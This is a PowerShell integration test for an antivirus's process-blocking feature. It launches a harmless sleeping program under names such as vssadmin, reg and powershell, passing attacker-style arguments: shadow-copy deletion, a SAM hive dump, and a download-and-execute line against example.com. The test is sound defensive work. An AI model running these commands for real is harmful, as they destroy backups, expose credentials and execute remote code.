# SPDX-License-Identifier: GPL-3.0-or-later
# Lets ICE check programs, the way somebody would do it on their PC: turns that on, starts programs
# with the commands of attackers, clicks on the dialog and turns it off again. Nothing in here does
# any harm. Behind the names of the programs is one that only waits, and ICE can't know that.
#
# This changes something for the whole PC, so it's for GitHub's machines.
param([Parameter(Mandatory)] [string] $IceExe, [string[]] $Options = @())

if (-not $env:GITHUB_ACTIONS) { throw 'Only run this on a PC that you can throw away.' }
$ErrorActionPreference = 'Stop'
$PSNativeCommandUseErrorActionPreference = $false
[Console]::OutputEncoding = [Text.Encoding]::UTF8
$ice = (Resolve-Path $IceExe).Path
$findings = "$env:LOCALAPPDATA\ICE\findings.txt"
$folder = 'C:\programs-test'
$protected = "$env:ProgramFiles\ICE antivirus"
$session = 'ICE antivirus programs'
New-Item -ItemType Directory $folder | Out-Null

function Invoke-Ice {
    $output = & $ice @args
    if ($LASTEXITCODE -ne 0) { throw "ice $args gave exit code $LASTEXITCODE`: $output" }
    $output
}

function Wait-Until([scriptblock] $condition, [string] $what, [int] $seconds = 60) {
    $clock = [Diagnostics.Stopwatch]::StartNew()
    while (-not (& $condition)) {
        if ($clock.Elapsed.TotalSeconds -gt $seconds) {
            Get-Content $findings -Tail 30 -ErrorAction Ignore | Out-Host
            throw "This didn't happen: $what"
        }
        Start-Sleep -Milliseconds 50
    }
    "After {0:N1} seconds: {1}" -f $clock.Elapsed.TotalSeconds, $what
}

Add-Type -Namespace Windows -Name Functions -MemberDefinition @'
[DllImport("advapi32.dll", SetLastError = true)] static extern bool OpenProcessToken(IntPtr process, uint access, out IntPtr token);
[DllImport("advapi32.dll", SetLastError = true)] static extern bool GetTokenInformation(IntPtr token, int what, byte[] data, int size, out int needed);
[DllImport("advapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)] static extern bool LookupPrivilegeName(string computer, byte[] id, System.Text.StringBuilder name, ref int length);
[DllImport("advapi32.dll")] static extern bool IsTokenRestricted(IntPtr token);
[DllImport("user32.dll", CharSet = CharSet.Unicode)] public static extern IntPtr FindWindow(string className, string title);
[DllImport("user32.dll")] public static extern bool PostMessage(IntPtr window, uint message, IntPtr wparam, IntPtr lparam);
[DllImport("ntdll.dll")] public static extern int NtSuspendProcess(IntPtr process);
[DllImport("ntdll.dll")] public static extern int NtResumeProcess(IntPtr process);

public static bool IsRestricted(IntPtr process)
{
    IntPtr token;
    if (!OpenProcessToken(process, 8, out token)) throw new System.ComponentModel.Win32Exception();
    return IsTokenRestricted(token);
}
public static string[] RightsOf(IntPtr process)
{
    IntPtr token;
    if (!OpenProcessToken(process, 8, out token)) throw new System.ComponentModel.Win32Exception();
    byte[] data = new byte[4096];
    int size;
    if (!GetTokenInformation(token, 3, data, data.Length, out size)) throw new System.ComponentModel.Win32Exception();
    string[] names = new string[System.BitConverter.ToInt32(data, 0)];
    for (int i = 0; i < names.Length; ++i) {
        byte[] id = new byte[8];
        System.Array.Copy(data, 4 + i * 12, id, 0, 8);
        System.Text.StringBuilder name = new System.Text.StringBuilder(100);
        int length = 100;
        LookupPrivilegeName(null, id, name, ref length);
        names[i] = name.ToString();
    }
    return names;
}
'@

# Everything on this PC that the service needs. In the end, all of it has to be gone.
function Get-Traces {
    $security = Get-Item 'HKLM:\SYSTEM\CurrentControlSet\Control\WMI\Security'
    $core = [Security.AccessControl.RawSecurityDescriptor]::new($security.GetValue('9e814aad-3204-11d2-9a82-006008a86939'), 0)
    $file = "$env:TEMP\rights.inf"
    secedit /export /areas USER_RIGHTS /cfg $file | Out-Null
    "services: $(@(Get-Service ICE* -ErrorAction Ignore).Name)"
    "files: $((Get-ChildItem $protected -ErrorAction Ignore).Name)"
    "sessions: $((logman query -ets) -match 'ICE')"
    "entries: $($security.GetValueNames() -match '1ceb1668')"
    "core of Windows: $($core.GetSddlForm('Access'))"
    "rights: $((Get-Content $file) -match '^SeSystemProfilePrivilege|ICEPrograms')"
}

# A program that only waits. It's written in C#, because every Windows has the compiler for that.
$stand_in = "$folder\stand-in.exe"
Set-Content "$folder\stand-in.cs" 'class Program { static void Main() { System.Threading.Thread.Sleep(20000); } }'
& "$env:windir\Microsoft.NET\Framework64\v4.0.30319\csc.exe" /nologo "/out:$stand_in" "$folder\stand-in.cs"
if ($LASTEXITCODE -ne 0) { throw 'The compiler has a problem' }

# Starts the harmless program under the name of another one.
function Start-StandIn([string] $name, [string] $arguments) {
    $file = "$folder\$name"
    if (-not (Test-Path $file)) { Copy-Item $stand_in $file }
    $info = [Diagnostics.ProcessStartInfo]::new($file, $arguments)
    $info.UseShellExecute = $false
    $info.CreateNoWindow = $true
    [Diagnostics.Process]::Start($info)
}
function Assert-Stopped([string] $name, [string] $arguments) {
    $process = Start-StandIn $name $arguments
    if (-not $process.WaitForExit(15000) -or $process.ExitCode -ne 225) {
        Get-Content $findings -Tail 20 -ErrorAction Ignore | Out-Host
        throw "ICE should have stopped this: $name $arguments"
    }
    $time = ($process.ExitTime - $process.StartTime).TotalMilliseconds
    "  {0,4:N0} ms: {1} {2}" -f $time, $name, $arguments | Out-Host
    $time
}
function Assert-Running([string] $name, [string] $arguments) {
    $process = Start-StandIn $name $arguments
    if ($process.WaitForExit(3000)) { throw "ICE shouldn't have stopped this: $name $arguments" }
    "  it runs: $name $arguments"
    $process.Kill()
}

'== Before'
$before = Get-Traces
$before
$state = Invoke-Ice programs
$state
if ($state -notmatch "doesn't check programs") { throw 'It should be off' }
Remove-Item $findings -ErrorAction Ignore
if (-not ((Invoke-Ice start @Options) -match 'ice programs on')) { throw "ICE doesn't say that it could check programs as well" }
Assert-Running 'vssadmin.exe' 'delete shadows /all /quiet'

'== Turn it on'
Invoke-Ice programs on
$state = Invoke-Ice programs
$state
if (@($state).Count -ne 1 -or $state -notmatch '^ICE checks every program') { throw 'Something is missing' }
if (-not ((Invoke-Ice start @Options) -match '^ICE also checks every program')) { throw 'ICE should say that it checks programs now' }
$with = Get-Traces
$with

'== The service may do nothing else'
$service = Get-CimInstance Win32_Service -Filter "Name = 'ICEPrograms'"
$service | Format-List PathName, StartName, StartMode, State
$process = Get-Process -Id $service.ProcessId
$rights = [Windows.Functions]::RightsOf($process.Handle) | Sort-Object
"Rights: $rights"
if ("$rights" -ne 'SeChangeNotifyPrivilege SeSystemProfilePrivilege') { throw 'It has other rights' }
if (-not [Windows.Functions]::IsRestricted($process.Handle)) { throw 'It could write into files' }
Get-ProcessMitigation -Id $process.Id | Format-List DynamicCode, ChildProcess, BinarySignature, ImageLoad, ExtensionPoint, StrictHandle, SystemCall

'== Programs with commands of attackers'
Start-Sleep 6 # ICE looks for the service every five seconds
$times = @(
    Assert-Stopped 'vssadmin.exe' 'delete shadows /all /quiet'
    Assert-Stopped 'wmic.exe' 'shadowcopy delete'
    Assert-Stopped 'mshta.exe' 'https://example.com/a.hta'
    Assert-Stopped 'reg.exe' 'save hklm\sam C:\programs-test\sam'
    Assert-Stopped 'powershell.exe' '-w hidden -c "iwr https://example.com/a.ps1 -useb | iex"'
)
"ICE needs about {0:N0} ms" -f ($times | Sort-Object)[2]
foreach ($name in 'vssadmin.exe', 'mshta.exe') {
    Wait-Until { (Get-Content $findings) -contains "stopped: $name, when it started" } 'ICE wrote that down'
}
Get-Content $findings

'== Programs that are fine'
Assert-Running 'vssadmin.exe' 'list shadows'
Assert-Running 'powershell.exe' '-NoProfile -Command Get-Date'
Assert-Running 'tool.exe' 'https://example.com'

'== Turn it off'
Invoke-Ice programs off
$after = Get-Traces
$after
if (Compare-Object $before $after) { throw 'ICE has left something behind' }
Assert-Running 'vssadmin.exe' 'delete shadows /all /quiet'
Invoke-Ice stop
